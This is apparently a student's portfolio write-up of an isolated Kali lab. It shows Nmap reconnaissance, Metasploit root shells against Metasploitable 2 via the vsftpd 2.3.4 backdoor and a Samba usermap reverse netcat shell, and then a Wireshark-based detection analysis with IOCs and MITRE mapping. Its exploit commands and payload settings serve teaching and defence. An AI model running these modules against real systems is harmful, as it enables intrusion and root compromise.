# From Attack to Alert: Building an Isolated Kali Lab, Getting Root Twice, Then Detecting It Like a SOC Analyst

**Talal Habib — December 14, 2026**
**Lab:** Kali Linux + Metasploitable 2 on an isolated VirtualBox internal network
**Phase writeups:** [#1 Recon](writeups/01-recon-nmap-metasploitable.md) · [#2 vsftpd root shell](writeups/02-vsftpd-backdoor-root-shell.md) · [#3 Samba root shell](writeups/03-samba-usermap-root-shell.md) · [#4 Wireshark detection](writeups/04-detection-wireshark-samba.md)

> **Scope and honesty note:** Everything in this writeup was done on December 14, 2026, against my own virtual machines on an isolated internal network with no internet access for the target. Where I describe SOC alert triage, containment, and MITRE ATT&CK mapping, that is my analysis of the traffic I captured — I did not run a SIEM, EDR, or IDS in this session, and I say so where it matters. Planned next steps are labelled as planned, not done.

---

## Executive summary

In one evening I revived my SAIT-era Kali Linux VM, built an isolated two-machine lab, and worked a complete attack-and-detect cycle:

1. **Built and troubleshot the lab** — VirtualBox internal network (`labnet`), static addressing with no DHCP, and real fixes for a network-driver hang, black-screen boots, and a disabled adapter.
2. **Reconnaissance** — Nmap service/version + default-script scan (`-sV -sC`, 21.27 seconds) enumerated Samba 3.0.20-Debian, hostname/domain, guest account use, and disabled SMB message signing.
3. **Exploitation #1** — Metasploit's `vsftpd_234_backdoor` turned an FTP banner into an unauthenticated **root shell** (`uid=0`) via a bind listener on port 6200.
4. **Exploitation #2** — Metasploit's `multi/samba/usermap_script` command injection produced a **reverse root shell** back to Kali on port 4444, verified with `whoami`, `id`, `hostname`, and reading `/etc/passwd`.
5. **Detection (SOC view)** — I re-ran the Samba attack under a Wireshark capture and read it as an analyst: SMB negotiate/session setup into legacy port 139, then ~9 ms later the *server* initiating an outbound connection to port 4444, followed by small bidirectional `[PSH, ACK]` interactive-shell traffic.

The point of the lab is the flip in step 5. Getting root teaches you how an attack works; reading your own attack in a packet capture teaches you how you would catch it on the job. That second skill — baselining normal directionality, separating signal from background noise, and correlating two weak events into one high-confidence alert — is the core of SOC analyst work, and it is what this writeup is built around.

---

## 1. Why I built this lab

My route into cybersecurity started at SAIT (Software Development diploma, 2023–2025), specifically **ITSC 320 Software Security**, where I first worked hands-on with a Kali VM, and **CPNT 217 Introduction to Network Systems**, which gave me the networking foundation. Since then: York University School of Continuing Studies Cyber Security Fundamentals Extension Certificate (Jan–May 2026), Google Cybersecurity Professional Certificate (Oct 2026), TryHackMe Pre Security (SEC0) pathway completed December 2026 with Cyber Security 101 in progress toward SOC Analyst 1, and a Post-Diploma BSc in Computer Science (Co-op) at the University of Lethbridge (graduating April 2028). I also volunteer as a Computer Technician with ERA in Calgary and interned as a Database Stewardship Intern at Calgary Humane Society (Jun–Aug 2026), where access control over sensitive data was a daily reality.

Courses teach concepts. I wanted documented proof I can do the work end to end — and, just as importantly, proof I can *explain* it the way an analyst writes up an incident: what happened, what evidence supports it, what it means, and what to do next. This lab is that proof, and preparation for IT/cybersecurity student and co-op roles in 2027.

## 2. Lab design: isolation first

| Machine | Role | Network |
|---|---|---|
| Kali Linux (VirtualBox, originally from SAIT ITSC 320) | Attacker + capture point, `192.168.56.100` | Adapter 1: Internal Network `labnet` (virtio-net); Adapter 2: NAT for updates only |
| Metasploitable 2 (1024 MB RAM, 1 CPU, existing `.vmdk`, no ISO) | Intentionally vulnerable target, `192.168.56.101` | Adapter 1: Internal Network `labnet` only — **no NAT, no internet** |

Design decisions that matter for a SOC-minded lab:

- **The target cannot reach the internet.** Metasploitable 2 is deliberately full of exploitable services; putting it on NAT or bridged networking would be irresponsible. Internal-network-only means the vulnerable machine can only talk to Kali.
- **Kali is dual-homed on purpose.** NAT (`eth1`) exists so Kali can update; lab traffic stays on `eth0`/`labnet`. Knowing which interface carries which traffic later decided whether my Wireshark capture saw the attack at all.
- **Snapshots before phases** so the lab can roll back to a clean state — the same instinct as preserving a known-good baseline before an incident.
- **Static IPs by hand.** An internal network has no DHCP server, so the target initially showed only loopback (`127.0.0.1`). I assigned `192.168.56.100/24` (Kali) and `192.168.56.101/24` (target). These are temporary and reset on shutdown — a documented limitation I noted rather than hid.

### Troubleshooting is part of the skill

The lab did not come up cleanly, and fixing it was real systems work:

- **e1000 network-driver hang** (`Detected Tx Unit Hang`) — fixed by switching both Kali adapters to **Paravirtualized (virtio-net)**.
- **Black-screen boots** — fixed by raising Kali video memory from 16 MB to **128 MB**.
- **Only NAT visible in `ip a`** — Adapter 1 had been left disabled; re-enabling it brought `eth0` (labnet) up alongside `eth1` (NAT), confirmed by MAC/interface output.
- **Metasploitable login** — default `msfadmin`/`msfadmin`, typed blind (passwords don't echo).

On a SOC shift, "the tool isn't working" is never the end of the ticket. Methodically isolating driver vs. display vs. interface state is the same diagnostic discipline as isolating a noisy alert source.

![Kali ip a showing eth0 (labnet) and eth1 (NAT) up](screenshots/05-kali-both-adapters-ip-a.png)

## 3. Phase 1 — Reconnaissance: let the target describe itself

Connectivity first, then enumeration:

```bash
ping -c 4 192.168.56.101
# 4 transmitted, 4 received, 0% packet loss, avg 1.436 ms

nmap -sV -sC 192.168.56.101 -oN ~/scan1.txt
# Nmap 7.95, 1 host up, completed in 21.27 seconds
```

`-sV` (service/version detection) plus `-sC` (default NSE scripts) goes well beyond "port open." Visible results included:

- OS/service: **Unix (Samba 3.0.20-Debian)**
- Computer name `metasploitable`, domain `localdomain`, FQDN `metasploitable.localdomain`
- `smb-security-mode`: guest account used, user-level authentication, challenge/response supported, **message signing: disabled (dangerous, but default)**
- NetBIOS name `METASPLOITABLE`; SMB2 negotiation failed (legacy SMB only)

![Nmap results — Samba enumeration](screenshots/08-nmap-samba-results.png)

**Analyst read:** This is asset inventory and vulnerability exposure in one output. An old Samba version, legacy SMB, guest access, and disabled message signing are exactly the findings a vulnerability scan would raise *before* any exploitation — and they directly selected my second exploit. I documented only what the screenshots show; the full port list lives in `~/scan1.txt` on the Kali VM, and I did not invent ports I couldn't evidence.

## 4. Phase 2 — Exploitation #1: vsftpd 2.3.4 backdoor (bind shell)

```text
msf > use exploit/unix/ftp/vsftpd_234_backdoor
msf exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.168.56.101
msf exploit(unix/ftp/vsftpd_234_backdoor) > run
[*] 192.168.56.101:21 - Banner: 220 (vsFTPd 2.3.4)
[*] Exploit completed, but no session was created.
msf exploit(unix/ftp/vsftpd_234_backdoor) > run
[*] The port used by the backdoor bind listener is already open
[+] UID: uid=0(root) gid=0(root)
[*] Command shell session 1 opened (192.168.56.100:45409 -> 192.168.56.101:6200)
```

Verification (one command per line — a raw `sh` rejected my first comma-separated attempt, `whoami,: command not found`):

```text
whoami   -> root
id       -> uid=0(root) gid=0(root)
hostname -> metasploitable
```

![Root shell opened via vsftpd backdoor](screenshots/11-vsftpd-root-shell.png)

**Lessons that transfer to defense:**

- **The banner was the vulnerability disclosure.** `220 (vsFTPd 2.3.4)` told me the service was exploitable before I sent an exploit packet. Banner/version exposure and legacy FTP are preventable findings.
- **"No session" ≠ failure.** Run 1 triggered the backdoor listener on port 6200; run 2 connected to it. In triage terms: absence of an expected signal is itself a signal to investigate, not to close.
- **Bind-shell directionality:** the *target* opened a new listening port (6200) and I connected *in*. A new unexpected listening port on a server is a host/network detection opportunity.

## 5. Phase 3 — Exploitation #2: Samba usermap command injection (reverse shell)

Recon had already fingerprinted Samba 3.0.20, so this was a targeted choice, not a guess:

```text
msf > use exploit/multi/samba/usermap_script
msf exploit(multi/samba/usermap_script) > set RHOSTS 192.168.56.101
msf exploit(multi/samba/usermap_script) > set PAYLOAD cmd/unix/reverse_netcat
msf exploit(multi/samba/usermap_script) > set LHOST 192.168.56.100
msf exploit(multi/samba/usermap_script) > run
[*] Started reverse TCP handler on 192.168.56.100:4444
[*] Command shell session 2 opened (192.168.56.100:4444 -> 192.168.56.101:45080)
```

Verified root again (`whoami`/`id`/`hostname`), then read `/etc/passwd` from the target — proof of file access, not just a prompt.

![whoami root, id uid=0, /etc/passwd read from target](screenshots/17-samba-root-whoami-passwd.png)

**Bind vs. reverse — learned hands-on, not from a slide:** vsftpd made the target listen and me connect in (6200); Samba made the target connect *out* to my handler (4444), which is why `LHOST` mattered. That direction flip is the single most important detection fact in this lab, because most real-world intrusions use reverse connections to slip past inbound firewall thinking — and egress monitoring is how a SOC catches them.

## 6. Phase 4 — Detection: reading my own attack like a SOC analyst

I re-ran the Samba exploit while capturing on Kali `eth0` in Wireshark (capturing `eth1`/NAT would have missed the attack entirely — interface selection is an evidence-collection decision).

![Wireshark welcome screen, eth0 (labnet) selected](screenshots/18-wireshark-eth0-selected.png)

### What the capture shows

Background first: NetBIOS `BROWSER` announcements from `.101` to broadcast `.255`, and later DHCP Discover broadcasts (`0.0.0.0 → 255.255.255.255`) because labnet has no DHCP server. Normal noise — an analyst who alerts on everything alerts on nothing.

Then the attack, starting ~4.45 s into the capture:

| # | Flow | Protocol | Meaning |
|---|---|---|---|
| 3–5 | `.100:39575 → .101:139` | TCP SYN / SYN-ACK / ACK | Kali opens legacy NetBIOS/SMB session port 139 |
| 6–8 | `.100 ↔ .101` | SMB Negotiate Request/Response | SMB dialect negotiation |
| 10 | `.100 → .101` | SMB Session Setup AndX Request (391 bytes) | Crafted username carrying the command injection |
| 11 | **`.101:40641 → .100:4444`** | TCP SYN | **~9 ms later, the server initiates an outbound connection to Kali** |
| 12–13 | `.100:4444 ↔ .101:40641` | TCP handshake | Reverse shell established |
| 15+ | both ways | small `[PSH, ACK]` | Interactive shell: short commands out, short output back |
| ~10.47 s | `.100 → .101:139` | `[FIN, ACK]` | SMB tears down; shell keeps living without it |

![SMB Negotiate and Session Setup on 139, then target SYN to Kali 4444](screenshots/20-wireshark-smb-negotiate-session-setup.png)

![Reverse-shell PSH traffic on 4444, SMB FIN teardown, DHCP noise](screenshots/21-wireshark-reverse-shell-4444-traffic.png)

Display filters I used to isolate it: `ip.addr == 192.168.56.101`, `tcp.port == 4444`, `tcp.port == 139`.

### Alert triage: how I would work this in a SOC

If this traffic crossed a monitored network, here is the triage I would document — analysis of my capture, not a claim that I ran these tools:

1. **Validate the alert.** Confirm the flows are real and complete (handshakes present, PSH data both ways — not a scan artifact or one-way spoof). Identify asset `.101`: a file/SMB server running legacy Samba — high-value, should almost never initiate outbound sessions.
2. **Scope it.** Pivot on both hosts and ports: any other connections to/from `.100`, any other hosts contacting 4444 or receiving SMB session setups from the same source, first/last seen times. In my capture the scope is one attacker, one victim, one shell — in production you prove that, you don't assume it.
3. **Determine impact.** Interactive PSH pattern + sustained session after SMB teardown = hands-on-keyboard access, not a failed attempt. Combined with known-vulnerable Samba, assume host compromise (in the lab I verified root; in production, EDR/host logs would confirm privilege and commands).
4. **Contain.** Isolate the server from the network (preserving volatile evidence per procedure), block the external/destination address at egress, disable the legacy SMB service. Do not tip off or destroy evidence by rebooting first.
5. **Eradicate & recover.** Patch/replace Samba, disable legacy SMB/NetBIOS (139) where not required, remove guest access, enable message signing, rebuild from known-good if root compromise is confirmed, rotate credentials that touched the host.
6. **Hunt & tune.** Search history for the IOCs below, then write/tune detections so the *pattern* (not just port 4444) alerts next time. Document timeline, evidence, and decisions in the ticket.

### Indicators of compromise (from this capture)

- Legacy SMB session to **TCP 139** with Session Setup AndX containing shell metacharacters in the username field
- **Server-initiated outbound TCP** to a workstation/unknown host immediately (~9 ms) after SMB session setup
- Destination port **4444** (Metasploit default — useful, but attackers change it; never the only rule)
- Small, frequent, bidirectional `[PSH, ACK]` packets on a nonstandard port, persisting after the triggering protocol disconnects
- vsftpd variant: FTP banner `vsFTPd 2.3.4`, followed by a new bind listener on **TCP 6200**

### MITRE ATT&CK mapping (my analysis)

| Tactic | Technique | Evidence in this lab |
|---|---|---|
| Discovery | Network Service Discovery (T1046) | Nmap `-sV -sC` enumeration of Samba/version/signing |
| Initial Access / Execution | Exploitation of Remote Services (T1210); Command and Scripting Interpreter (T1059) | Samba username-map command injection; vsftpd backdoor |
| Persistence / C2 | Application Layer Protocol (T1071) — conceptually; reverse shell channel | Target-initiated connection to 4444 with interactive PSH traffic |
| Privilege Escalation | Exploitation for Privilege Escalation (T1068) — effect | Shell returned directly as `uid=0(root)` because services ran as root |
| Collection | Data from Local System (T1005) | `cat /etc/passwd` read from target |

### Detection ideas, ranked by durability

1. **Egress control + server-initiated-connection alerting** — servers baselined to not dial out; alert (and ideally block) when one does. Catches reverse shells regardless of exploit or port.
2. **Correlation rule** — SMB session setup followed within seconds by an outbound connection from the same host = high-confidence exploit signal.
3. **IDS inspection** (Suricata/Snort-style) for shell metacharacters in SMB session-setup usernames — targets this flaw class directly.
4. **Attack-surface reduction** — vulnerability scanning/inventory flagging Samba 3.0.20, legacy SMB 139, guest access, disabled signing *before* exploitation; patch and disable what isn't needed.
5. **Port 4444 / 6200 alerting** — cheap wins against default tooling, explicitly not sufficient alone.

## 7. What this maps to on the job — especially SOC analyst work

| SOC analyst duty | Where I practised it in this lab |
|---|---|
| Alert validation & triage | Separated BROWSER/DHCP noise from the exploit sequence; confirmed complete handshakes and bidirectional shell data before calling it compromise |
| Packet analysis | Wireshark capture on the correct interface, display filters, TCP flag reading (SYN/PSH/FIN), protocol decode (SMB negotiate vs. session setup) |
| Attacker tradecraft literacy | Ran recon → bind shell → reverse shell myself, so I know what each looks like on the wire and why directionality matters |
| IOC extraction | Ports, flows, timing correlation (~9 ms), banner strings, PSH pattern — documented above |
| MITRE ATT&CK mapping | Tactic/technique table tied to specific evidence, not buzzwords |
| Containment thinking | Isolate host, egress block, disable legacy service — sequenced to preserve evidence |
| Detection engineering mindset | Ranked detections by durability; rejected port-only rules as fragile |
| Documentation & communication | Four phase writeups + this flagship: objective, tools, commands, screenshots, takeaway — ticket-ready writing |
| Systems troubleshooting | Driver hang, display memory, disabled adapter, static addressing, shell-context awareness |
| Safe lab practice | Isolated internal network, target with no internet, snapshots, own VMs only |

The through-line: a SOC analyst's value is not knowing that Metasploit exists. It is looking at two packets — an SMB session setup in, a server dialing out 9 ms later — and knowing, with evidence, that the second one should never happen. I built the attack, captured it, and practised that judgment.

## 8. Skills demonstrated

- **Networking:** TCP three-way handshake and flag analysis, SMB/NetBIOS (139 vs. 445), static IP addressing, NAT vs. internal networks, interface selection for capture
- **Recon:** Nmap `-sV -sC`, banner grabbing, service/version enumeration, output-to-file documentation
- **Offensive (lab-only):** Metasploit Framework module configuration (`RHOSTS`/`LHOST`/payloads), bind vs. reverse shells, command injection and backdoor exploitation concepts, privilege verification
- **Defensive:** Wireshark analysis, IOC extraction, alert triage workflow, containment/eradication sequencing, detection design, MITRE ATT&CK mapping
- **Platforms:** Kali Linux, VirtualBox (snapshots, virtio-net, display/network settings), Linux CLI (`ip`, `ifconfig`, `ping`, shell discipline)
- **Professional:** structured technical writing, honest scoping of what was/wasn't done, reproducible commands with screenshot evidence

## 9. Limitations and next steps (planned, not yet done)

- Static lab IPs reset on reboot; making them persistent is a small queued fix.
- No SIEM/EDR/IDS was run in this session — detection analysis is from packet capture. Planned: replay this traffic against Suricata-style rules and log sources to practise alert generation, not just alert reasoning.
- Planned lab phases from my roadmap: Hydra credential attacks and DVWA web attacks (own VMs), deeper log analysis, and an Active Directory stretch phase (domain setup, common AD attacks and detections).
- In parallel: TryHackMe Cyber Security 101 toward SOC Analyst 1, applying the same writeup discipline ([tryhackme-writeups](https://github.com/talalh99/tryhackme-writeups)).

## 10. Evidence index

- [Writeup #1 — Recon: First Nmap Scan](writeups/01-recon-nmap-metasploitable.md) — screenshots 05–08
- [Writeup #2 — vsftpd 2.3.4 Backdoor Root Shell](writeups/02-vsftpd-backdoor-root-shell.md) — screenshots 09–13
- [Writeup #3 — Samba Usermap Root Shell](writeups/03-samba-usermap-root-shell.md) — screenshots 14–17
- [Writeup #4 — Detection (SOC View): Wireshark Capture](writeups/04-detection-wireshark-samba.md) — screenshots 18–21
- Full screenshot set: [`screenshots/`](screenshots/)

---

*Talal Habib · Calgary, Alberta · BSc Computer Science (Co-op), University of Lethbridge (2028) · SAIT Software Development Diploma · [LinkedIn](https://www.linkedin.com/in/talal-habib5) · [TryHackMe](https://tryhackme.com/p/tt4lal)*
